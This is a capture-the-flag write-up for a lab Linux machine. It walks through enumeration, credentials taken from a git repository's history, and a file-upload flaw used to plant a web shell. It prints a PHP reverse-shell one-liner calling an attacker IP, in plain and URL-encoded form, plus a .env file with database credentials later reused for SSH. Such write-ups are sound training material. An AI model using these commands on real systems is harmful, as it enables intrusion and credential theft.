# Orion

#### Difficulty: Easy | OS: Linux

## Information Gathering

First thing we do when approaching a new machine is a port scanning with `nmap` to see what services are exposed:

![nmap](images/nmap.png)

From this scan we see that we have only SSH and a Web Server; we go check the server on port 80:

![web1](images/web.png)

It seems like there is just an html page; the only interesting thing we find is this email address.

## Web Enumeration

Let's try to enumerate for subdomains using ```gobuster```:

![vhost](images/vhost.png)

## Information Gathering

We can now start a new information gathering process on the just found subdomains.

Let's go check ```billing.nexus.htb```; we get a redirect to ```/admin/login```and we are presented to this login page:

![billing](images/billing.png)

We will come back to this later; let's now check ```git.nexus.htb```:

![git](images/git.png)

Exploring this page we can access to this repository:

![git2](images/git2.png)

Looking in commits history we find these credentials in the ```.env``` file:

![env](images/env.png)

Going back to ```billing.nexus.htb```, we get a successful login as ```j.matthew@nexus.htb:N27xh!!2ucY04```:

![krayin](images/krayin.png)

## Exploitation

Looking for known vulnerabilities, we find that this service is affected by ```CVE-2026-36340```, which allows us to upload arbitrary files via the email composition feature.

We can proceed uploading a web shell:

![mail](images/mail.png)

We can now interact with the uploaded web shell by visiting ```http://billing.nexus.htb/storage/emails/1/webshell.php```.

Let's set up a listener on our machine and send this command to get a reverse shell:

```bash
php -r '$sock=fsockopen("10.10.15.150",5555);exec("/bin/bash <&3 >&3 2>&3");'
```

The URL encoded version becomes:
```bash
php%20-r%20%27%24sock%3Dfsockopen%28%2210.10.15.150%22%2C5555%29%3Bexec%28%22%2Fbin%2Fbash%20%3C%263%20%3E%263%202%3E%263%22%29%3B%27
```
Let's now trigger the reverse shell:

![www-data](images/www-data.png)

## Information Gathering

Now that we have access to the target machine, we start looking around; we find these new credentials:


```bash
cat /var/www/krayin/.env

DB_CONNECTION=mysql
DB_HOST=127.0.0.1
DB_PORT=3306
DB_DATABASE=krayin
DB_USERNAME=krayin
DB_PASSWORD=y27xb3ha!!74GbR
DB_PREFIX=
```
We can access to the database but it looks like a rabbit hole.

After seeing that the previous password was re-used for the web service, we try to use the new one to login to ```ssh``` and we successfully get access as ```jones```.




